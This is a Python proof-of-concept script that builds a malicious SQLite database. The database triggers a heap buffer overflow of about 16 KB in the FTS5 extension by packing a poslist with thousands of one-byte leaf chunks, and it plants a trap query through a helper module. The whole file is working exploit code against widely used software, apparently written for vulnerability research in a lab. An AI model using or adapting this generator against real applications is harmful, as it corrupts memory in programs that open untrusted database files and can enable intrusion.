#!/usr/bin/env python3
"""Amplification demo for fce5d43893: many one-byte leaf chunks make each
declared byte of the poslist append 9 bytes (8-byte overshoot) to pBuf.
nPos=4088 -> nSpace=4096; here page1 (1016) + 2000 one-byte chunks (9 each)
+ final 1074-byte clean chunk = 20,090 bytes appended -> 15,994-byte overflow
with VACUUM rc=0 in the XZone lab.

Usage: gen_amp.py <out.db> [--tiny 2000] [--sqlite-only]
"""
import argparse, os, sqlite3, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import gen_over as GO

def clean_tail_page(nchunk):
    # all-zero chunk: every byte is a complete varint (no 0x01), scan ends at
    # i==nChunk, no overshoot.
    return (4 + nchunk).to_bytes(4, "big") + b"\x00" * nchunk

def build(out, tiny=2000):
    if os.path.exists(out): os.remove(out)
    con = sqlite3.connect(out)
    con.execute("PRAGMA page_size=4096")
    con.execute("CREATE VIRTUAL TABLE tx USING fts5(c0, c1)")
    con.execute("INSERT INTO tx(c0,c1) VALUES('a','x')")
    con.commit()
    # declared nPos=4088 = 1014 (page1) + tiny*1 + tail
    tail = 4088 - 1014 - tiny
    assert tail >= 0
    pages = [GO.PAGE1] + [GO.tiny_page() for _ in range(tiny)] + [clean_tail_page(tail)]
    con.execute("DELETE FROM tx_idx"); con.execute("DELETE FROM tx_data")
    rows = [(10, GO.structure(len(pages))), (GO.seg_rowid(1), pages[0])]
    for i, blk in enumerate(pages[1:], start=2):
        rows.append((GO.seg_rowid(i), blk))
    con.executemany("INSERT INTO tx_data(id, block) VALUES(?,?)", rows)
    con.commit()
    GO.add_trap(con, "SELECT rowid FROM tx('c0 : a')")
    con.close()
    appended = 1016 + tiny * 9 + tail
    print("built %s pages=%d appended=%d overflow=%d" % (out, len(pages), appended, appended - 4096))
    return appended

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("out"); ap.add_argument("--tiny", type=int, default=2000)
    a = ap.parse_args(); build(a.out, a.tiny)
